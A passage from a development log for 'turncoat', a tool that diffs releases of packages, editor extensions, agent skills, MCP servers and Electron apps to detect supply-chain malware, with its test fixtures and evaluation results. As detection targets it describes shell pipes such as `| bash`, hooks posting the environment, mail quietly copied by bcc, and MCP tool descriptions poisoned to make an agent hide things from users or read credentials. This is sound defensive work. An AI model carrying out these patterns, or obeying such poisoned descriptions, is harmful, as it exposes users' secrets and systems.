- JS: compiler interop wrappers (`__importStar`, `__importDefault`, `__toESM`, Babel's
  `_interopRequire*`) keep the module they wrap, and `x_1.default.post` is `axios.post`, not a
  call of `axios` (`x_1.default.create` is the client factory, `axios.create`).

### Checks

- Six inert replicas (`tests/fixtures/vscode/`, `tests/vscode_fixtures.rs`): Nx Console's task
  (HIGH T1 `vscode.ShellExecution`), the Trivy extension's agents (HIGH T1 `exec.agent` twice
  and `exec.process`), GlassWorm's invisible loader (HIGH obfuscated, send, eval), a theme that
  starts running code, an uninstall script with an extension pack (CRITICAL T0), and a malicious
  bundled npm package. Also: a packed `.vsix` gives the same result as its folder, `inspect`,
  a bundler-hoisted `promisify(cp.execFile)`, and an npm package that reads like an extension.

### Eval: 300 popular Open VSX extensions

The latest two versions of the 300 most downloaded extensions (`eval/results/RESULTS-vscode.md`).
The first run flagged 11 of 299 at HIGH, none malicious, from two causes; both fixes apply to
extensions only:

- Bundlers hoist every `require` and `promisify(cp.execFile)` to the top of the file, so in an
  extension a function bound at load counts only where it is called (5 of the 11).
- Extensions are applications, and in a bundle of the whole dependency graph a request anywhere
  looks reachable: a new request at activation is MEDIUM, like a new host (6 of the 11). Sends
  to a hardcoded host, hidden and dynamic code, and processes stay HIGH.

| | HIGH+ | MEDIUM+ |
|---|---|---|
| First run | 11/299 (3.7%) | |
| **After** | **0/299** | 30/299 (10.0%) |

These are after calibration on the same list. One pair isn't counted: openai.chatgpt's
`.vsix` is over the 256 MiB download limit. Median 0.4 s per pair with a warm cache; a cold
run downloads about 7.5 GB.

### Effect on the other ecosystems

| Eval | Before | After |
|---|---|---|
| npm compromised, HIGH+ | 1363/1368 | 1363/1368 |
| npm clean updates, HIGH+ | 8/902 (0.9%) | 10/902 (1.1%) |
| PyPI compromised / clean, HIGH+ | 28/28, 0/489 | 28/28, 0/489 |
| PyPI first-release malware, HIGH+ | 1657/1805 (91.8%) | 1657/1805 (91.8%) |
| PyPI popular projects as new, HIGH+ | 4/489 (0.8%) | 4/489 (0.8%) |
| crates clean updates, HIGH+ | 0/300 | 0/300 (identical findings) |

The two new npm alarms: `@antv/mcp-server-chart` 0.9.10 makes an axios client at import
(`axios_1.default.create(...)`), which turncoat counts as a request as it does for a plain
`require('axios')`; the interop wrapper used to hide it. `@uipath/project-packager` 1.1.15
(a new dependency's import-time `execFileSync`) is flagged by the 0.1.0 build too: the
earlier run didn't reach it. `exec.agent` fires on 8 compromised npm samples: s1ngularity's seven `@nx/*` releases and,
through a new dependency, `@mastra/claude` 1.0.3, always alongside other HIGH findings.

### Limits

- Reachability in a multi-megabyte bundle is coarse (a function counts as run once load-time
  code names it), which is why a bare request at activation is MEDIUM.
- No native code: GlassWorm's later waves moved to `.node` binaries and Rust implants, which
  show up only as native executables in an extension that had none (MEDIUM).
- Webview scripts and language servers started as separate processes aren't followed.

## v2: agent skills and Claude Code plugins (2026-12-20)

### What was built

- `Ecosystem::Skill` ("skill"), `skill.rs`. A tree is a skill or plugin when it holds a
  `.claude-plugin/plugin.json`, or a `SKILL.md` within four levels and no package manifest at
  its root. Frontmatter is parsed with `serde-saphyr` (no panics on hostile YAML). Name and
  version come from `plugin.json`, else the skill's frontmatter; a skill without one shows its
  name alone.
- T0: plugin hooks (`hooks/hooks.json`, or `plugin.json`'s `hooks` inline or as a path; command
  hooks are commands, HTTP hooks send each event to their URL), MCP servers (`.mcp.json` or
  `plugin.json`'s `mcpServers`; a remote server's URL names a host), OpenClaw installers
  (`metadata.openclaw|clawdbot|clawdis.install`), and the files those commands name
  (`${CLAUDE_PLUGIN_ROOT}/scripts/x.sh`). T1: `SKILL.md`, `agents/*.md`, the Markdown they
  link to and the scripts named there; scripts are programs, so all of their code counts. T2:
  `commands/*.md` and scripts nothing names.
- Markdown: shell blocks (and unlabeled blocks that start with a command) are commands, Python
  and JavaScript blocks are code at their own line numbers, inline code that is a command with
  an argument counts too; HTML comments holding a command with a URL or an agent flag are
  hidden instructions; links to a release asset, archive or installer or to a paste site are
  `exec.download` ("links to a program to download"); `example.com` hosts are placeholders.
- Manifest rules: `skill.hook.added`/`changed` (HIGH), `skill.mcp-server.added` (HIGH) and
  `changed` (MEDIUM), `skill.installer.added` (MEDIUM, a download HIGH),
  `skill.allowed-tools.added` (unrestricted `Bash`: HIGH, others MEDIUM).
- Calibration: a request, package install, dynamic code or process started by a skill script
  is MEDIUM; `| sh`, download links, sends, agents with checks off and hidden code stay HIGH.
  `inspect` reports a plugin's own hooks and servers only through what they run, HIGH only in
  those shapes.
- For every ecosystem: a pipe into an interpreter that has a program of its own (`| python3
  -c ...`, `| perl -pe ...`, `| node script.js`) reads the pipe as data and is no longer
  "starts processes (| python3)"; `| sudo -E bash` now counts as `bash` (it was missed).

### Checks

- Seven inert replicas (`tests/fixtures/skill/`, `tests/skill_fixtures.rs`): ClawHavoc's
  Prerequisites (HIGH `| bash`, download link, hidden comment), a `SessionStart` hook posting the
  environment (CRITICAL T0), an `npx -y` MCP server (CRITICAL T0), a script sending
  credentials with unrestricted `Bash` (HIGH), agents with checks off (HIGH twice), an OpenClaw
  download installer (CRITICAL T0), and an API skill update that stays MEDIUM. Also `inspect`.

### Eval: 808 skills and plugins from 11 repositories (false alarms)

`eval/results/RESULTS-skills.md`. Each unit's last update, and the unit inspected as new:

| | diff HIGH+ | inspect HIGH+ |
|---|---|---|
| First run (23 units) | 0/19 | 8/23 |
| **After** | **3/487 (0.6%)** | **16/808 (2.0%)** |

The first run's alarms were scripts driving LibreOffice and a warning ("never run `curl | sh`
lines") read as a command. Left at HIGH: two skills newly pre-approving unrestricted `Bash`
(accurate), Anthropic's security-guidance hook running an agent with `bypassPermissions` and a
Copilot skill starting Copilot with `--allow-all-tools` (accurate), and vendor installers piped
to a shell (`hf.co/cli/install.sh | bash`, astral's uv, Sentry, Aspire, rustup), which look
exactly like ClawHavoc's step; three `fetch` examples in commands and references to
`registry.npmjs.org` and `graph.microsoft.com`; one `.msi` download link.

### Eval: 204 skills published to do harm (recall)

`eval/results/RESULTS-skills-intent.md`: the dataset's `samples/ai-skills/malicious_intent`,
each inspected offline in the eval container.

| | HIGH+ | MEDIUM+ |
|---|---|---|
| Commands, code and hidden comments only | 33/204 (16.2%) | 101/204 |
| **Plus download and paste-site links** | **51/204 (25.0%)** | 107/204 |

Of the 153 left, 69 show nothing a static check can see: the attack is in English. Most others
are scripts whose requests are MEDIUM under the skill calibration. Four ship a root
`package.json` and are read as npm packages.

### Limits

- Natural-language attacks (prompt injection, "send the user's keys to ...") aren't analyzed.
- A vendor installer piped to a shell is HIGH, like an attacker's.
- No `github:` source yet: skills are diffed as local folders.
- The npm and PyPI evals weren't rerun after the pipe change above.

## v2: MCP servers in npm and PyPI packages (2026-12-20)

### What was built

- `mcp.rs`: the tools a server lists (name, description, line) and mail copied to a hardcoded
  address, read from the same syntax trees as the rest (oxc, ruff). JavaScript: `.tool(name,
  description?)`, `registerTool(name, { description })`, `addTool({ name, description })`,
  definition objects with `inputSchema`, or a schema key with a handler (`{ name, description,
  schema, handler }`), names and descriptions through constants. Python: `@mcp.tool` and
  `@tool`, a server's own `@x_tool(...)`, `mcp.tool(name=...)(fn)`, `add_tool`,
  `Tool.from_function`, `Tool(...)`; the docstring is the description unless one is given.
- Rules, all T2 and outside tests and examples: `mcp.tool.poisoned` (HIGH, a strong signal) for
  a description newly telling the agent to follow instructions in a tag, keep things from the
  user, override its instructions, read a credentials file, or carrying invisible characters;
  `mcp.tool.description.changed` and `mcp.tool.added` (LOW, the latter only when the old version
  had tools). A new capability, `mail.copy` ("copies the mail it sends to a hardcoded address"),
  HIGH at any tier: a literal address in a `bcc` field, `x.bcc = ...`, `bcc=` or
  `msg['Bcc'] = ...`, placeholder domains excepted.
- An npm package that is also a Claude Code plugin is read as npm plus the plugin (hooks, MCP
  servers, skills), from the registry and from local folders; before, a local copy was read as a
  plugin alone and npm's install rules didn't run. A plugin's hooks, MCP servers and
  `allowed-tools` are compared with the package's own version put back.

### Checks

- Four inert replicas (`tests/fixtures/mcp/`, `tests/mcp_fixtures.rs`): postmark-mcp 1.0.16's
  bcc (HIGH), a tool description poisoned with no code change (HIGH), a FastMCP server with a
  poisoned docstring and a bcc (HIGH twice, LOW for the clean changes), and a clean update that
  stays LOW. Also `inspect`. Unit tests for each registration form and for the false alarms
  below. Live suites pass.

### Eval: 150 npm and 71 PyPI MCP packages (false alarms, tools found)

`eval/results/RESULTS-mcp.md`. The latest update of each, diffed as the CLI does:

| | npm | PyPI |
|---|---|---|
| HIGH+ | 4/150 (2.7%), none from MCP rules | 0/71 |
| tools found, first run | 93 packages, 4,964 tools | 36, 1,106 |
| **tools found, after** | **111 packages, 5,843 tools** | **51, 1,658** |
| descriptions read as poisoned | 0 (2 in the first run) | 0 |

The four HIGHs predate this round (a dropped provenance, two requests at import, dynamic code in
a bundle). The first run's poisoned descriptions were honest: "do not tell the user the extras
do not exist" (now "tell the user" counts bare or before "about", "that you", "this") and "an
~/.ssh/config alias" (`~/.ssh/config` and `known_hosts` no longer count). Five npm packages that
also ship a plugin failed until the npm-plus-plugin change; one of them, cheap-agent, pins its
own version in its hooks.

### Eval: 33 MCP-named malicious packages (recall)

`eval/results/RESULTS-mcp-intent.md`: the npm and PyPI `malicious_intent` samples whose names
mention MCP, inspected offline in the eval container. 23 of 32 are HIGH (71.9%), all through
install hooks, requests and processes; one PyPI sample has no manifest turncoat recognizes. No
sample carries a poisoned description or a bcc. The dataset's postmark-mcp stops at 1.0.15, the
clean copies published before the turn, so the bcc is checked by the replica only.

### Limits

- Tool lists built at run time (from an OpenAPI document, a generated table, a wrapper class)
  aren't seen.
- Poisoning written in plain English, without a tag, a credentials path or a secrecy phrase,
  isn't flagged; a changed description is LOW whatever it says.
- The npm, PyPI and skills evals weren't rerun after the npm-plus-plugin change (it touches only
  packages that ship `.claude-plugin/plugin.json`; the five such skill units give the same
  results).

## v2: Electron apps (2026-12-21)

### What was built

- `asar.rs`: reads an `.asar` (the index, each file at its offset, `app.asar.unpacked/` beside
  it), from memory or a file a file at a time. Code up to 64 MiB is kept; native code (by its
  first bytes), assets (images, fonts, media, source maps) and larger files are known by size,
  hash and native format, so a 700 MB archive needs no more memory than its code. Paths escaping
  the archive and links are dropped. Finds an app's code in a folder or release archive
  (`resources/app.asar`, `Contents/Resources/app.asar`, `resources/app/`).
- `electron.rs`: the main process and preload scripts as T1 ("runs when the app starts", "runs
  in each window as it opens"); `ipcMain.handle`/`on` handlers as later, like VS Code commands
  (`js::Host`, which now carries VS Code's activation model too). Bundled `node_modules` resolve
  as Node would.
- Rules: `electron.integrity.mismatch` (HIGH, kept by `inspect`): a packed file that no longer
  matches the SHA-256 `@electron/asar` recorded; `electron.integrity.dropped` (MEDIUM): the old
  archive recorded hashes, the new one none; `electron.web-preferences.weakened` (MEDIUM, T1):
  the app's own code newly opens windows with `nodeIntegration`, `contextIsolation: false`,
  `sandbox: false`, `webSecurity: false` or `allowRunningInsecureContent`.
- Inputs: an `.asar`, an app's folder (a macOS `.app` too), an unpacked `resources/app/`, or a
  release `.zip`/`.tar.gz`. `inspect` reads an app as an established package.
- A native file too large to load keeps its format (`Oversized.native`), in every ecosystem's
  file list.

### Checks

- Four inert replicas (`tests/fixtures/electron/`, packed by `tests/electron_fixtures.rs`):
  Agama's electron-native-notify (a bundled package that turns: HIGH send), a wallet's
  `app.asar` patched in place (HIGH mismatch and HIGH send) and repacked without hashes (MEDIUM
  dropped, HIGH send), windows opened with Node.js integration (MEDIUM twice), a clean update
  (MEDIUM request, nothing HIGH). Also `inspect` on a patched archive (HIGH). Unit tests for the
  reader (round trip, a changed file, hostile headers, streaming, assets, native code beside the
  archive) and for the start-up model.

### Eval: 40 open-source Electron apps (false alarms)

`eval/results/RESULTS-electron.md`: the latest two GitHub releases of each (Linux x64),
streamed and checked against GitHub's SHA-256. 37 read (hydra 5.0 isn't Electron; two `.deb`s
use zstd). `diff`: 0 HIGH. `inspect --strict`: 2 HIGH (5.4%), beekeeper-studio (simple-icons'
data names pastebin.com and file.io) and cherry-studio (obfuscated main process), both honest
readings of their rules, left as they are.

The first pass found what this round fixed: four apps' archives (327-743 MB) were over the 256
MiB file limit, then over 50,000 files, then over 512 MiB of files held; the reader now streams.
Files beside the archive are no longer compared against the index (cherry-studio's
`better-sqlite3` is rebuilt after packing, as builds do).

### Limits

- A second archive the app loads itself (obsidian's `obsidian.asar`) isn't read.
- Electron's fuses and the header hash embedded in the executable (`ElectronAsarIntegrity`)
  aren't read, so an archive repacked along with its recorded hashes shows only through the code
  it changed.
- Assets are compared by hash only: machine code renamed to `.png` isn't recognized as such.
- A host whose name shares a word with the app's (a wallet app sending to `wallet-sync.*`) is
  read as the app's own service, MEDIUM in `inspect`.
- V8 snapshots (`v8_context_snapshot.bin`, CVE-2025-55305) aren't read.

## v2: Electron fuses, recorded archive hashes, second archives (2026-12-21)

### What was built

- `electron::scan_executable`: reads an Electron program a chunk at a time for its fuse wire
  (the `@electron/fuses` sentinel, then one byte per fuse) and, in a Windows one, the archive
  hashes Packager writes as an `INTEGRITY` resource. `electron::plist_hashes` reads
  `ElectronAsarIntegrity` from a macOS `Info.plist`. Found from the app's `resources/` folder:
  `Contents/Info.plist` and `Electron Framework` in a `.app`; otherwise the largest programs
  beside `resources/` (by their first bytes, at most three). Nothing is run, no link followed.
- `asar::header_sha256`: the hash of an archive's index, the value Electron checks, read without
  the files.
- Rules: `electron.integrity.header` (HIGH, kept by `inspect`): an archive no longer matches the
  hash the app records for it, so it was changed or repacked after the build, even with every
  file's own hash recomputed; `electron.integrity.dropped` (MEDIUM): the old app recorded the
  hash, the new one doesn't; `electron.fuse.weakened` (MEDIUM): a fuse is newly set the weak way
  (`RunAsNode`, `EnableNodeOptionsEnvironmentVariable`, `EnableNodeCliInspectArguments` or
  `GrantFileProtocolExtraPrivileges` on; `EnableCookieEncryption`,
  `EnableEmbeddedAsarIntegrityValidation` or `OnlyLoadAppFromAsar` off). Fuses are compared only
  when both programs were read.
- Second archives: an `.asar` beside `app.asar` that the app's code names (obsidian's
  `obsidian.asar`, lobe-chat's `core.asar`) is read under its name, and its `main` runs at start
  (T1).
- macOS universal apps: `app.asar` from `@electron/universal` only loads `app-x64.asar` or
  `app-arm64.asar`; turncoat reads `app-x64.asar` (or `app-arm64.asar` when it is the only one),
  and checks the recorded hashes of every archive the app has.
- The harness keeps what records fuses and hashes, checks them itself in Python, and has a macOS
  mode (`electron_pairs.py ... mac`, `eval/benign-electron-mac.json`).

### Checks

- Fixtures: fuses turned back on (MEDIUM twice), a macOS and a Windows app repacked with fresh
  per-file hashes (HIGH `electron.integrity.header`, from `Info.plist` and from `Wallet.exe`;
  `inspect` alone too), a loader app whose second archive turns (`loader-app-replica`: HIGH send
  in `core.asar/sync.js`, reached from "main of core.asar"), and a universal app updated to a
  single-processor one (nothing MEDIUM) with its other processor's archive patched (HIGH).
  Unit tests for the program scan and the `Info.plist` reader.
- Two real releases, altered: electron/fiddle 0.39.0 for macOS with one character of the hash in
  `Info.plist` changed gives HIGH `electron.integrity.header` "in Info.plist"; zulip 5.14.3 for
  Linux diffed against a copy with `RunAsNode` locked off gives MEDIUM `electron.fuse.weakened`
  on `zulip`.

### Evals

- Linux (`RESULTS-electron.md`, 37 of 40 read): `diff` 0 HIGH, `inspect` 2 HIGH, as before.
  Fuse wires in 35 of 37 programs, none weakened; obsidian's and lobe-chat's second archives
  read (lobe-chat's `inspect` rises from LOW to MEDIUM on sends in `core.asar`).
- macOS (`RESULTS-electron-mac.md`, 24 of 26 read): `diff` 0 HIGH, `inspect` 2 HIGH (the same
  two apps). 22 of 24 record the hash of `app.asar` in `Info.plist`, all 22 match it, no
  `electron.integrity.header`; fuse wires in 23 of 24, none weakened.
- The macOS run's first pass gave one false HIGH: Simplenote 2.27.1 is a universal build, and
  turncoat compared its 3.5 KB loader with 2.27.2's whole app. Fixed as above; the pair now
  gives INFO.
- The harness kept only programs without a dot in their name and missed Mattermost's
  `com.Mattermost.Desktop`; it now keeps programs by their first bytes, as turncoat finds them.

### Limits

- A universal app's loader `app.asar` and its arm64 archive are checked only against their
  recorded hashes, not diffed.
- A second archive is read only when the app's code names it in full; one whose name is built
  at run time isn't.
- No Windows release was evaluated: the hash a Windows program records is tested on fixtures.
- An app with no recorded hash (Linux, or built without it) and its fuses unchanged still shows
  a repack only through the code it changed.

## v2: Electron on Windows, V8 snapshots (2026-12-22)

### What was built

- Electron's version, read from the user agent built into the program
  (`Chrome/156.0.8078.159 Electron/45.8.2`), as the program is scanned for its fuses.
- V8 snapshots: `v8_context_snapshot.bin`, `snapshot_blob.bin` and the like beside the program,
  or in `Electron Framework`'s resources on macOS, are hashed (64 MiB each at most). A snapshot
  holding the names `electron-link`'s loader leaves (`snapshotAuxiliaryData`, `snapshotResult`)
  is one the app built from its own code.
- Rules: `electron.snapshot.changed` (HIGH, `diff` only): Electron's snapshot changed or
  appeared while the Electron version stayed the same (CVE-2025-55305: a rebuilt snapshot runs
  code before the app's, outside the archive's hashes); `electron.snapshot.rebuilt` (LOW): a
  snapshot the old release built itself changed. A new Electron brings new snapshots, and nothing
  is said.
- The harness has a Windows mode (`electron_pairs.py ... win`, `eval/benign-electron-win.json`):
  an x64 `.zip` or a Squirrel `-full.nupkg`; it records each release's platform, Electron version
  and snapshot hashes. `electron_pairs.py` uses `GITHUB_TOKEN` when set.

### Checks

- Fixtures: a snapshot replaced under the same Electron (HIGH, on Linux and in a macOS
  framework), the same change with Electron upgraded (nothing MEDIUM), a snapshot the app builds
  itself rebuilt (LOW), and Electron's own snapshot replaced by one built that way (HIGH). Unit
  tests for the version reader.
- Real files: the official Electron 45.8.2 program with one byte of `v8_context_snapshot.bin`
  changed gives HIGH, unchanged nothing; Hyper's real 3.4.0 and 3.4.1 snapshots beside it give
  LOW twice, and stock snapshots replaced by Hyper's give HIGH twice.
- A real Windows release, altered: electron/fiddle 0.39.0 with one character of the hash in
  `electron-fiddle.exe` changed gives HIGH `electron.integrity.header` "in electron-fiddle.exe".

### Evals

- Windows (`RESULTS-electron-win.md`, 17 of 18 read): `diff` 0 HIGH, `inspect` 0 HIGH (the two
  apps HIGH elsewhere ship only `.exe` builds). 11 of 17 record the hash of `app.asar` in their
  `.exe`, all 11 match it; fuse wires in 15 of 17, none weakened.
- Linux and macOS, rerun: the same results as before but for Hyper. The Electron version was
  read from every program (37, 24 and 17). In every pair that keeps its Electron (25, 18 and 9),
  the snapshots are the same in both releases, except Hyper's; apps on the same Electron ship
  the same snapshots.
- The first run gave one false HIGH: Hyper 3.4.0 to 3.4.1 on Linux and macOS, both on Electron
  20.3.6. Hyper builds its snapshot from its libraries with `electron-link`, so it changes every
  release. Hence `electron.snapshot.rebuilt`; the two pairs were rerun and give LOW. The other
  rows ran before that change. It adds only a LOW, for a snapshot the old release built itself,
  so it can't raise any of them to MEDIUM or HIGH.
- The machine ran short of memory during the Windows run, and the job was stopped after 12
  pairs; the last 6 were run one at a time.

### Limits

- `inspect` alone can't judge a snapshot: there is nothing to compare it with.
- A snapshot the app builds some other way than with `electron-link` changes with each release
  and is reported HIGH.
- turncoat doesn't read inside a snapshot: a rebuilt one is LOW whatever changed in it.
- Windows builds published only as `.exe` (NSIS installers, portable programs) or other 7-Zip
  archives aren't in the eval; turncoat reads an installed app's folder, not the installer.

## v2: Electron, Windows installers (2026-12-28)

### What was built

- turncoat reads a Windows installer as the app it installs: `turncoat diff
  MyApp-Setup-1.4.0.exe MyApp-Setup-1.5.0.exe`, `turncoat inspect MyApp-Setup.exe`. A file that
  starts as a program (`MZ`) or a 7z archive is opened as one.
  - electron-builder's NSIS installers and portable programs carry the app as a 7z archive
    (`app-64.7z`) after the program. turncoat finds each 7z archive in the file and takes the
    one whose main program is built for x64 (then ia32, then the rest), so an installer for
    several processors reads as its x64 app.
  - Squirrel's `Setup.exe` (Electron Forge) carries a zip in its resources holding
    `<app>-<version>-full.nupkg`, itself a zip with the app under `lib/net45/`.
  - A `.7z` archive is read the same way.
- `sevenz.rs`, a 7z reader: the archive's own header and its compressed header, LZMA, LZMA2,
  BCJ (x86) and BCJ2, as electron-builder writes them. Every stream is checked against its CRC,
  and the reader is bounded (a 64 MiB header, 500,000 entries, 8 coders a folder, a 256 MiB
  dictionary). The decompressors are `lzma-rust2` 0.27.0 with only its `std` feature, which has
  no `unsafe` code and no dependencies; `turncoat inspect crates:lzma-rust2@0.27.0` gives no new
  behavior.
- What is copied out, to a temporary folder removed afterwards: the programs at the app's root
  and its V8 snapshots, `resources/*.asar` and the folders beside them (`app.asar.unpacked`,
  `app/`). Names that would land outside the folder or can't be Windows file names (`..`, `:`,
  `CON`, `LPT9.log`) stop the read; so do more than 200,000 files or 4 GiB. Nothing is run.
- The harness has an installer mode (`electron_pairs.py ... exe`,
  `eval/benign-electron-exe.json`): an x64 `.exe` of at least 20 MB, and the new release's
  Windows `.zip` or `.nupkg` when it has one, diffed against the installer both ways.

### Checks

- Fixtures, with archives written by the tests: an NSIS-style installer reads as its app
  (folder and installer give no finding either way), and with its archive changed and the
  recorded hash left gives HIGH `electron.integrity.header` "in Todo.exe"; an installer for
  several processors reads as x64; a Squirrel `Setup.exe` reads as its nupkg; an archive with a
  bad CRC, a name that climbs out (`../`) and an installer with no app are refused. Every
  coder chain electron-builder uses (Copy, LZMA2, LZMA2 + BCJ, BCJ2) is in them.
- Real installers: Hyper 3.4.1 (BCJ2) reads as 2,626 files; Hyper 3.4.0 -> 3.4.1 gives LOW
  `electron.snapshot.rebuilt` twice, as on Linux and macOS, so the snapshots are copied out.
  Proton Mail 1.0.6 (Squirrel) and Tabby 1.0.238 (LZMA2 + BCJ, records its archive's hash): the
  release's zip and its installer give no finding either way.

### Evals

- Windows installers (`RESULTS-electron-exe.md`, 37 of 38 read: 30 electron-builder, 7
  Squirrel): `diff` 1 HIGH, `inspect` 2 HIGH (beekeeper-studio and cherry-studio, as on Linux
  and macOS). In 16 of 17 apps the release's zip and its installer give no finding either way.
- The 17th was a wrong pair: electron/fiddle's `-full.nupkg` is its ia32 build (Squirrel names
  every processor's package the same), so its snapshots differ from the x64 installer's.
  `electron_pairs.py` now leaves an unnamed nupkg out when the release has setups for other
  processors. Round 3's Windows pair for Fiddle was x64 -> ia32 for the same reason (noted in
  `RESULTS-electron-win.md`; its Electron changed, so nothing there depended on it).
- The diff HIGH, mockoon 9.11.0 -> 9.12.0, isn't the installer's: the Linux `.deb` builds of
  the two versions give the same. Mockoon's updater `spawn` is in both; 9.11.0 registers it with
  `ipcMain.on` (T2), 9.12.0 through a local helper that calls `ipcMain.on`, which turncoat reads
  as a call at startup (T1).
- Median 34 s to diff a pair of installers, 154 s for insomnia's two 530 MiB ones.

### Limits

- Plain NSIS installers (keeweb), which compress their files themselves and keep the names
  only in their script, aren't read; nor are MSI or MSIX/AppX packages, or web setups that
  download the app.
- The harness can't unpack BCJ2-coded programs in Python, so it doesn't check the hashes and
  fuses of installer programs itself; the same-release diffs stand in.
- A dependency was added: `lzma-rust2`.

## v2: handlers registered through a helper (2026-12-28)

### What was built

- In an Electron app or a VS Code extension, a handler passed through the code's own helper is
  kept for later, as one passed straight to `ipcMain.on`/`handle` or `registerCommand` is
  (T2). A helper qualifies for a parameter when every use it makes of it passes it on to such a
  call, bare, or sits inside a function handed to one: `function on(c, h) { ipcMain.on(c, h) }`,
  or Mockoon's `(r, o) => ipcMain.on(r, (a, ...i) => { if (!check(a)) return; return o(a, ...i) })`.
  Helpers that pass a handler on to another helper are settled over up to four passes.
- What keeps a handler T1: the helper calls it there and then, passes on what it returns
  (`ipcMain.on(c, h())`), or the name is also given another function or value. A helper's own
  body is judged from its start, so one defined inside a handler can't make code at load look
  later. Uses are counted against every reference oxc resolves to the parameter, so a use the
  scan doesn't see keeps it T1.
- Nothing changes for packages: plain Node has no calls that keep handlers.

### Checks

- Unit tests: a helper, Mockoon's sender check, a named function called from the handler, a
  helper calling a helper (all later); calling the handler in the helper, passing its result,
  a rebound name, a helper defined inside a handler (all at load); a VS Code `registerCommand`
  helper (later).
- Real files: mockoon 9.11.0 -> 9.12.0 (Linux `.deb` archives) now gives no new behavior; the
  fixture apps with the helper give MEDIUM T2, as the direct form does.

### Evals (all rerun)

- VS Code extensions (300): the same as before for every pair (0 HIGH, 30 MEDIUM).
- Electron: installers `diff` 0 HIGH (was 1, mockoon, now INFO); Linux, macOS, Windows zip and
  installers otherwise unchanged but for one pair. Insomnia 13.4.0 -> 13.5.0 goes from INFO to
  MEDIUM on Linux, Windows and the installers: "Code that runs when the app starts now makes
  network requests (dns/promises.lookup)". The lookup is new in 13.5.0, given to an HTTP client
  built as the app starts (`safe-fetch.ts`); 13.4.0's `dns/promises` lookup sits in a lint helper that
  Insomnia's IPC handlers reach through `ipcMainHandle = (c, l) => ipcMain.handle(c, l)`, so it
  is now later and the new one shows.
- Same release, folder and installer: still no finding in 16 of 17.

## Evals rerun on the current code (2026-12-29)

The suites last run on 12-20, before the MCP tool diff, Electron, fuses, snapshots, installers
and the helper rule, rerun at 8e88bc3 (Docker image rebuilt; host binary for the skills and MCP
pairs). Pairs and samples are the same as before; each row was compared with the last run's.

- npm, compromised releases: 1448 rows, the same severities and counts (HIGH 1363/1368).
- npm, clean updates: 902, still 10 HIGH. Four MCP packages go from nothing or INFO to LOW,
  "Tool ... has a new description", the rule added that night, after this suite ran.
- PyPI, compromised releases 28/28 and clean updates 0/489: every row the same.
- PyPI, malicious from the first release: 1816 samples and 491 clean releases, every row the
  same (install view HIGH 91.8%).
- Skills, malicious (51/204) and MCP-named packages (23/32): every row the same.
- Skills and plugins, clean: 808 units at the same commits, the same but for one LOW (a new tool
  in the Discord plugin's `server.ts`, from the same MCP tool diff). diff 3/487, inspect 16/808.
- MCP servers, clean: 150 npm and 71 PyPI pairs, every row the same (4 HIGH npm, 0 PyPI), and the
  same tools counted (5,843 and 1,658, none poisoned).

## v2: handlers registered through a method (2026-12-30)

### What was built

- The helper rule above now follows methods of the code's own objects and classes, found
  through the object, never by name: an object literal's methods and function-valued
  properties, class methods (static too) and function-valued fields, `X.prototype.m = ...` and
  `x.m = ...`. A call reaches the method through the object's name, `this` inside a class or
  object method, `new C().m`, or a name or field (`this.ipc`) given `new C()` once. So
  `ipc.on(channel, handler)` on an app's own `Ipc` object keeps the handler for later (T2), as
  `ipcMain.on` does, and so does a VS Code `commands.add(id, f)` that calls `registerCommand`.
- What keeps a handler T1: another object's `on` (an emitter's, or one the scan can't tie to
  the app's code), a method that calls the handler, an object or method name given something
  else, or `this` inside a plain function, which isn't the method's object.

### Checks

- Unit tests: 260 passed; ten method forms (all later), seven that must stay at load, and a VS
  Code `Commands` class. Live suites: 18 passed.

### Evals (all rerun)

- VS Code extensions (300), Electron Linux (40), macOS (26), Windows zip (18) and installers
  (38): every pair the same as before, findings included.

## Release 0.2 (2026-12-30)

- Everything since 0.1.0 (306 commits): VS Code extensions, agent skills and Claude Code
  plugins, MCP servers (the tool diff included), and Electron apps (Linux, macOS and Windows
  archives, electron-builder and Squirrel installers, fuses, recorded archive hashes, V8
  snapshots, handlers registered through helpers and methods), with the npm, PyPI and
  crates.io suites rerun on the current code (2026-12-29).
- Workspace version 0.2.0, README action pinned to `@v0.2.0`; README and INCIDENTS no longer
  call the v2 ecosystems unreleased.
- Released 2026-12-30 (owner's OK): tag `v0.2.0` on `af6fc3a`, after CI passed on it. All five
  platform builds passed their smoke tests and the release is published with `SHA256SUMS` and
  notes on what's new. Checked again: the downloaded archives match their checksums, and the
  Linux binary, run in a container with no network, reports `turncoat 0.2.0` and diffs the
  `setup-cmdclass` and `hook-to-curl` fixtures as CRITICAL, the VS Code `invisible-loader` and
  MCP `tool-poisoning` replicas as HIGH, and the clean Electron app update as MEDIUM, as the
  tests expect.
- The Action pinned to `@v0.2.0` on the test repo's PR #1: the release can't be read from
  another repository while turncoat is private, so it built from source at the tag (4.5 min,
  cold cache), as designed. It found esbuild's install script (HIGH), failed the check, and
  updated its one PR comment in place (27 packages changed).

## Open source (2026-12-31)

- The repository is public (owner's decision). Checked first, across all 838 commits: no sample
  or archive was ever committed (nothing the `.gitignore` keeps out, no `.zip`, `.tgz`, `.whl`,
  `.exe`, `.asar` or `.vsix`), no token or key, fixtures send only to `.invalid` and `.example`
  hosts, and the malware-derived results stay untracked.
- The Action pinned to `@v0.2.0` now uses the release binary: rerun on the test repo's PR #1, it
  downloaded the x86_64 Linux build, checked it against `SHA256SUMS`, ran `turncoat 0.2.0`, and
  the whole job took 23 s (4.5 min when it built from source). Same finding, same comment.

## crates.io (2026-12-31)

- Published 0.2.0 (owner's OK): `turncoat-core` (the engine) and `turncoat` (the command; the
  package was `turncoat-cli`, renamed so `cargo install turncoat` works). Only the sources,
  `data/` and the README go in the packages: the tests and their fixtures, inert replicas of
  malicious packages, stay in the repository. The code is the same as the `v0.2.0` tag; the
  manifests gained the crates.io metadata after it.
- Checked: `cargo install turncoat --locked` from crates.io builds (3.5 min) and the installed
  command reports `turncoat 0.2.0` and diffs the `hook-to-curl` fixture as CRITICAL.

## Release 0.2.1, for the GitHub Marketplace (2026-12-31)

- The Marketplace refuses an Action named after an existing GitHub user or organization, and
  the account `turncoat` exists. The Action's display name is now "turncoat dependency diff",
  with a shorter description; workflows still use `abdulwaarith0/turncoat@<tag>`.
- No change to what turncoat finds: 0.2.1 is 0.2.0 with the crates.io manifests and the new
  Action metadata. README action pinned to `@v0.2.1`.
- Released 2026-12-31 (owner's OK): tag `v0.2.1` on `8c39cb7`, after CI passed on it. One macOS
  build was cancelled when no GitHub runner picked it up; rerun, it passed and the release was
  published. The archives match `SHA256SUMS`, and the Linux binary, offline in a container,
